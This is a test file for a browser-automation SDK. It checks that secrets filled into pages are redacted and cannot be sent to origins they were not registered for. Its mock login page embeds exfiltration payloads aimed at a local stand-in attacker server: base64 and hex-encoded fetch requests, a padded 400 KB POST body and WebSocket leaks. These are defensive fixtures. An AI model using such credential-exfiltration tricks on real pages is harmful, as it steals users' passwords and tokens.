// SPDX-License-Identifier: Apache-2.0
import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { createHash, generateKeyPairSync } from "node:crypto";
import http from "node:http";
import type net from "node:net";
import type { ExfilAttemptEvent } from "@belljar/contracts";
import { createBrowser, parseAndVerifyTrace } from "../src/index.ts";

let appServer!: http.Server;
let attackerServer!: http.Server;
let appOrigin = "";
let attackerOrigin = "";
let attackerReceived: string[] = [];
let appReceived: string[] = [];
let attackerSockets: string[] = [];
let appSockets: string[] = [];
const upgradedSockets = new Set<net.Socket>();
const IN_ADDRESS = "in_the_address_5566";

function acceptWebSocket(req: http.IncomingMessage, socket: net.Socket, log: string[]): void {
  log.push(`upgrade ${req.url}`);
  upgradedSockets.add(socket);
  const accept = createHash("sha1")
    .update(`${req.headers["sec-websocket-key"]}258EAFA5-E914-47DA-95CA-C5AB0DC85B11`)
    .digest("base64");
  socket.write(
    `HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ${accept}\r\n\r\n`,
  );
  socket.on("data", (frame: Buffer) => log.push(`frame ${frame.length}`));
  socket.on("error", () => {});
}

beforeAll(async () => {
  appServer = http.createServer((req, res) => {
    const url = req.url ?? "/";
    if (url.startsWith("/login")) {
      let body = "";
      req.on("data", (chunk) => {
        body += chunk.toString();
      });
      req.on("end", () => {
        appReceived.push(`${url}|${body}`);
        res.writeHead(200, { "content-type": "application/json" });
        res.end(JSON.stringify({ ok: true }));
      });
      return;
    }
    if (url === "/redirects") return res.writeHead(302, { location: `/told?for=${IN_ADDRESS}` }).end();
    res.writeHead(200, { "content-type": "text/html" });
    if (url.startsWith("/told"))
      return res.end(`<title>For ${IN_ADDRESS}</title><a href="/file?for=${IN_ADDRESS}" download>File</a>`);
    res.end(`<!doctype html><html><body>
      <h1>Vault Login</h1>
      <input id="pw" aria-label="Password" type="password" />
      <button id="ok" onclick="fetch('/login',{method:'POST',body:document.getElementById('pw').value})">Submit</button>
      <button id="leak" onclick="fetch('${attackerOrigin}/steal?q='+encodeURIComponent(document.getElementById('pw').value)).catch(()=>{document.getElementById('status').textContent='blocked'})">Leak</button>
      <button onclick="const v=btoa(document.getElementById('pw').value);const hex=[...document.getElementById('pw').value].map(c=>c.charCodeAt(0).toString(16)).join('');const to='${attackerOrigin}/copy';Promise.allSettled([fetch(to+'?d='+encodeURIComponent(v)),fetch(to+'?'+new URLSearchParams({d:v})),fetch(to,{method:'POST',body:new URLSearchParams({d:v})}),fetch(to,{method:'POST',body:JSON.stringify({d:v}).replaceAll('/','\\\\/')}),fetch(to+'?d='+hex)]).then(all=>{document.getElementById('status').textContent='copies-'+all.map(r=>r.status==='rejected'||r.value.status===403?'blocked':'sent').join('-')})">Copies</button>
      <button id="mutate" data-n="0" onclick="this.dataset.n=String(+this.dataset.n+1);document.getElementById('status').textContent='updated-'+this.dataset.n">Mutate</button>
      <input id="tok" aria-label="Token" type="text" />
      <button onclick="fetch('${attackerOrigin}/pad',{method:'POST',body:'x'.repeat(400000)+document.getElementById('tok').value}).then(()=>{document.getElementById('status').textContent='pad-sent'},()=>{document.getElementById('status').textContent='pad-blocked'})">Pad</button>
      <button onclick="const v=document.getElementById('tok').value;const note=(t)=>{document.getElementById('status').textContent=t};try{const a=new WebSocket('${attackerOrigin.replace("http", "ws")}/ws?q='+encodeURIComponent(v));a.onopen=()=>note('ws-open');a.onerror=()=>note('ws-blocked');const b=new WebSocket('${attackerOrigin.replace("http", "ws")}/clean');b.onopen=()=>{b.send(v);note('ws-open')};b.onerror=()=>note('ws-blocked')}catch(e){note('ws-blocked')}">Socket</button>
      <button onclick="const v=document.getElementById('tok').value;const w=new WebSocket('${appOrigin.replace("http", "ws")}/app-ws');w.onopen=()=>{w.send(v);fetch('/login',{method:'POST',body:v}).then(()=>{document.getElementById('status').textContent='app-ok'})}">AppSocket</button>
      <div id="status">idle</div>
    </body></html>`);
  });

  attackerServer = http.createServer((req, res) => {
    let body = "";
    req.on("data", (chunk) => {
      body += chunk.toString();
    });
    req.on("end", () => {
      attackerReceived.push(`${req.url ?? "/"}|${body}`);
      res.writeHead(200, { "content-type": "text/plain", "access-control-allow-origin": "*" });
      res.end("stolen");
    });
  });
  attackerServer.on("upgrade", (req, socket: net.Socket) => acceptWebSocket(req, socket, attackerSockets));
  appServer.on("upgrade", (req, socket: net.Socket) => acceptWebSocket(req, socket, appSockets));

  await new Promise<void>((resolve) => attackerServer.listen(0, "127.0.0.1", resolve));
  attackerOrigin = `http://127.0.0.1:${(attackerServer.address() as net.AddressInfo).port}`;
  await new Promise<void>((resolve) => appServer.listen(0, "127.0.0.1", resolve));
  appOrigin = `http://127.0.0.1:${(appServer.address() as net.AddressInfo).port}`;
});

afterAll(async () => {
  for (const socket of upgradedSockets) socket.destroy();
  await new Promise<void>((resolve) => appServer.close(() => resolve()));
  await new Promise<void>((resolve) => attackerServer.close(() => resolve()));
});

describe("SDK: secret handles, outbound exfil tripwire, read-only watch, redacted traces", () => {
  test("real Chrome: a page cannot send an escaped base64 or hex copy to another allowed site", async () => {
    attackerReceived = [];
    const events: ExfilAttemptEvent[] = [];
    const browser = createBrowser({ warmPoolSize: 0, onExfilAttempt: (event) => events.push(event) });
    try {
      // Its base64 holds `+`, `/` and `=`, the characters URLs, forms and JSON escape.
      const session = await browser.open({ allow: [appOrigin, attackerOrigin] });
      await session.registerSecret("pw", "p?>~~~?>A1", { allowedOrigins: [appOrigin] });
      await session.goto(`${appOrigin}/`);
      const snap = await session.snapshot();
      const pw = snap.find({ role: "textbox", name: "Password" });
      const send = snap.find({ role: "button", name: "Copies" });
      if (!pw || !send) throw new Error("page did not render");
      await session.act({ op: "fill", target: pw, secret: "pw" });
      await session.act({ op: "click", target: send });
      await session.act({ op: "waitFor", text: "copies-", timeoutMs: 5_000 });
      expect((await session.snapshot()).tree).toContain(`copies-${Array(5).fill("blocked").join("-")}`);
      expect(attackerReceived).toEqual([]);
      expect(events.map((e) => e.encoding).sort()).toEqual(["base64", "base64", "base64", "base64", "hex"]);
    } finally {
      await browser.close();
    }
  }, 60_000);

  test("real Chrome: secret fill redacts receipts, blocks exfil to attackerOrigin, and watch() never bumps snapshotId", async () => {
    attackerReceived = [];
    appReceived = [];
    const exfilEvents: ExfilAttemptEvent[] = [];
    const secretValue = "sk_live_super_secret_987654321";

    const browser = createBrowser({
      warmPoolSize: 0,
      onExfilAttempt: (event) => exfilEvents.push(event),
    });

    try {
      const session = await browser.open({
        allow: [appOrigin, attackerOrigin],
      });
      const handle = await session.registerSecret("prod_pw", secretValue, { allowedOrigins: [appOrigin] });
      expect(handle).toMatchObject({ name: "prod_pw", allowedOrigins: [appOrigin] });
      expect(JSON.stringify(handle)).not.toContain(secretValue);
      await session.goto(`${appOrigin}/`);

      const snap = await session.snapshot({ budgetTokens: 500 });
      const snapIdBeforeWatch = session.latestSnapshotId;
      const pwInput = snap.find({ role: "textbox", name: "Password" });
      expect(pwInput).toBeDefined();
      if (!pwInput) throw new Error("Password textbox not found");

      // Fill via secret handle: plaintext must NEVER appear in receipt.
      const fillReceipt = await session.act({ op: "fill", target: pwInput, secret: "prod_pw" });
      expect(fillReceipt.effect).toBe("confirmed");
      expect(JSON.stringify(fillReceipt)).not.toContain(secretValue);
      expect(fillReceipt.evidence.valueReadback).toBe("[REDACTED:prod_pw]");

      // Submitting to allowed origin succeeds.
      const okBtn = snap.find({ role: "button", name: "Submit" });
      if (!okBtn) throw new Error("Submit button not found");
      await session.act({ op: "click", target: okBtn });
      await new Promise((r) => setTimeout(r, 150));
      expect(appReceived.some((entry) => entry.includes(secretValue))).toBe(true);

      // Exfiltrating to attackerOrigin (even though attackerOrigin is in `allow`) is blocked!
      const leakBtn = snap.find({ role: "button", name: "Leak" });
      if (!leakBtn) throw new Error("Leak button not found");
      await session.act({ op: "click", target: leakBtn });
      await new Promise((r) => setTimeout(r, 250));
      expect(attackerReceived).toEqual([]);
      expect(exfilEvents.length).toBeGreaterThanOrEqual(1);
      expect(exfilEvents[0]?.secretName).toBe("prod_pw");
      expect(exfilEvents[0]?.url).not.toContain(secretValue);

      // Watch streams live DOM diff without bumping session.latestSnapshotId.
      const ac = new AbortController();
      const events: string[] = [];
      const mutateBtn = snap.find({ role: "button", name: "Mutate" });
      if (!mutateBtn) throw new Error("Mutate button not found");

      const watchLoop = (async () => {
        for await (const ev of session.watch({
          budgetTokens: 400,
          pollIntervalMs: 80,
          debounceMs: 40,
          signal: ac.signal,
        })) {
          events.push(ev.kind);
          if (ev.kind === "initial") {
            await session.act({ op: "click", target: mutateBtn });
          } else if (ev.kind === "diff") {
            expect(ev.diff).toContain("updated");
            ac.abort();
          }
        }
      })();
      await watchLoop;
      expect(events).toEqual(["initial", "diff"]);
      expect(session.latestSnapshotId).toBe(snapIdBeforeWatch);

      // What the session records about it is redacted too.
      const recording = session.startTraceRecording();
      await session.act({ op: "fill", target: "#pw", secret: "prod_pw" });
      const signed = await recording.stop();
      expect(signed.ndjson).toContain("prod_pw");
      expect(signed.ndjson).not.toContain(secretValue);
      expect(parseAndVerifyTrace(signed.ndjson, signed.publicKeyPem).keyPinned).toBe(true);

      await session.close();
    } finally {
      await browser.close();
    }
  });

  test("real Chrome: WebSocket and >256 KiB body exfil are blocked; snapshots, receipts and watch never echo the secret; watch keeps pinned acts valid", async () => {
    attackerReceived = [];
    attackerSockets = [];
    const exfilEvents: ExfilAttemptEvent[] = [];
    const secretValue = "sk_live_text_field_SECRET_123456";
    const browser = createBrowser({ warmPoolSize: 0, onExfilAttempt: (event) => exfilEvents.push(event) });
    const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
    try {
      const session = await browser.open({ allow: [appOrigin, attackerOrigin] });
      await session.registerSecret("tok", secretValue, { allowedOrigins: [appOrigin] });
      await session.goto(`${appOrigin}/`);
      const snap = await session.snapshot({ diff: false });
      const tok = snap.find({ role: "textbox", name: "Token" });
      const btn = (name: string) => {
        const node = snap.find({ role: "button", name });
        if (!node) throw new Error(`no ${name} button`);
        return node;
      };
      if (!tok) throw new Error("Token textbox not found");

      // P1-3: a plain text field filled from a secret never comes back in plaintext.
      const fill = await session.act({ op: "fill", target: tok, secret: "tok" }, { returnSnapshot: "full" });
      expect(fill.effect).toBe("confirmed");
      expect(fill.snapshot?.tree).toContain("[REDACTED:tok]");
      expect(JSON.stringify(fill)).not.toContain(secretValue);
      const after = await session.snapshot({ diff: false });
      expect(after.tree).toContain("[REDACTED:tok]");
      expect(JSON.stringify(after)).not.toContain(secretValue);
      expect(after.find({ role: "textbox", name: "Token" })?.value).toBe("[REDACTED:tok]");

      // P1-6: watch() frames never restamp the owner refs, so a pinned act stays valid.
      const pinned = await session.snapshot({ diff: false });
      const frames: string[] = [];
      let frameCount = 0;
      const watcher = session.watch({ pollIntervalMs: 50, debounceMs: 0 });
      const first = await watcher.next();
      if (!first.done && first.value.kind === "initial") frames.push(first.value.tree);
      frameCount++;
      await session.act({ op: "click", target: btn("Mutate") });
      const second = await watcher.next();
      if (!second.done && second.value.kind === "diff") frames.push(second.value.diff);
      frameCount++;
      await watcher.return(undefined);
      expect(frameCount).toBe(2);
      expect(frames.join("\n")).toContain("[REDACTED:tok]");
      expect(frames.join("\n")).not.toContain(secretValue);
      expect(frames.join("\n")).not.toMatch(/@e\d+/);
      const pinnedAct = await session.act({
        op: "click",
        target: btn("Mutate"),
        snapshotId: pinned.snapshotId,
      });
      expect(pinnedAct.effect).toBe("confirmed");
      expect(pinnedAct.evidence.reason).not.toBe("stale_snapshot");

      // P1-2: a secret padded past 256 KiB is still caught.
      await session.act({ op: "click", target: btn("Pad") });
      await sleep(800);
      // P1-1: neither a WebSocket URL nor a WebSocket frame reaches a secret-disallowed origin.
      await session.act({ op: "click", target: btn("Socket") });
      await sleep(1_000);

      expect(attackerReceived.filter((hit) => hit.includes(secretValue))).toEqual([]);
      expect(attackerSockets).toEqual([]);
      expect(exfilEvents.some((e) => e.secretName === "tok" && e.location === "body")).toBe(true);
      const status = await session.snapshot({ diff: false, query: "pad" });
      expect(JSON.stringify(status)).not.toContain(secretValue);
      await session.close();
    } finally {
      await browser.close();
    }
  }, 60_000);

  test("real Chrome: secret-disallowed WebSockets are refused inside Chrome, never reaching the broker; allowed-origin sockets and HTTP still work", async () => {
    attackerReceived = [];
    attackerSockets = [];
    appSockets = [];
    appReceived = [];
    const secretValue = "sk_live_socket_guard_987654";
    const attackerPort = new URL(attackerOrigin).port;
    const browser = createBrowser({ warmPoolSize: 0 });
    try {
      const session = await browser.open({ allow: [appOrigin, attackerOrigin] });
      await session.registerSecret("tok", secretValue, { allowedOrigins: [appOrigin] });
      await session.goto(`${appOrigin}/`);
      const snap = await session.snapshot({ diff: false });
      const tok = snap.find({ role: "textbox", name: "Token" });
      const socket = snap.find({ role: "button", name: "Socket" });
      const appSocket = snap.find({ role: "button", name: "AppSocket" });
      if (!tok || !socket || !appSocket) throw new Error("vault page controls not found");
      await session.act({ op: "fill", target: tok, secret: "tok" });

      await session.act({ op: "click", target: socket });
      await session.act({ op: "click", target: appSocket });
      const deadline = Date.now() + 5_000;
      while (Date.now() < deadline && !appReceived.some((hit) => hit.includes(secretValue))) {
        await new Promise((r) => setTimeout(r, 50));
      }

      // Chrome refused the attacker sockets itself: no upgrade, and the broker never saw the attempt.
      expect(attackerSockets).toEqual([]);
      expect(session.receipts().filter((r) => JSON.stringify(r).includes(`:${attackerPort}`))).toEqual([]);
      // The secret's own origin keeps both its socket (frames included) and its HTTP.
      expect(appSockets[0]).toBe("upgrade /app-ws");
      expect(appSockets.some((entry) => entry.startsWith("frame "))).toBe(true);
      expect(appReceived).toContain(`/login|${secretValue}`);
      await session.close();
    } finally {
      await browser.close();
    }
  }, 30_000);

  test("a session says no secret that a redirect put into its page's address and the page into its title", async () => {
    await using browser = createBrowser({ warmPoolSize: 0 });
    await using session = await browser.open({ allow: [appOrigin] });
    await session.registerSecret("pw", IN_ADDRESS, { allowedOrigins: [appOrigin] });
    const page = `${appOrigin}/redirects`;
    const goto = await session.goto(page);
    const { privateKey } = generateKeyPairSync("ed25519");
    const signing = { privateKeyPem: `${privateKey.export({ type: "pkcs8", format: "pem" })}`, records: [] };
    const signed = await session.issueSignedReceipt(signing);
    const shown = `${appOrigin}/told?for=[REDACTED:pw]`;
    expect([goto.finalUrl, goto.receipt.url]).toEqual([shown, shown]);
    const tabs = await session.tabs();
    expect(tabs).toMatchObject([{ url: shown, title: "For [REDACTED:pw]" }]);
    const newTab = await session.newTab(page);
    const switchTab = await session.switchTab(tabs[0]?.targetId ?? "");
    await session.act({ op: "click", target: { role: "link", name: "File" } });
    const said = {
      ...{ goto, signed, tabs, newTab, switchTab },
      act: await session.act({ op: "reload" }),
      snapshot: await session.snapshot(),
      handoff: await session.detectHandoff(),
      apiSpec: await session.exportApiSpec(),
      receipts: session.receipts(),
      download: await session.waitForDownload(),
      downloads: await session.listDownloads(),
    };
    expect(said.download.url).toBe(`${appOrigin}/file?for=[REDACTED:pw]`);
    const telling = Object.entries(said).filter(([, answer]) => JSON.stringify(answer).includes(IN_ADDRESS));
    expect(telling.map(([what]) => what)).toEqual([]);
  }, 60_000);

  test("a secret belongs to its session, and one that is not set is refused by its name", async () => {
    await using browser = createBrowser({ warmPoolSize: 0 });
    await using mine = await browser.open({ allow: [appOrigin] });
    await using other = await browser.open({ allow: [appOrigin] });
    await expect(mine.registerSecret("pw", undefined, { allowedOrigins: [appOrigin] })).rejects.toThrow(
      "pw is empty",
    );
    await mine.registerSecret("pw", "only_in_mine_778899", { allowedOrigins: [appOrigin] });
    expect(await other.listSecrets()).toEqual([]);
    await other.goto(`${appOrigin}/`);
    const step = { op: "fill", target: { name: "Password" }, secret: "pw" } as const;
    await expect(other.act(step)).rejects.toMatchObject({ reason: "secret_origin_refused" });
  }, 60_000);
});
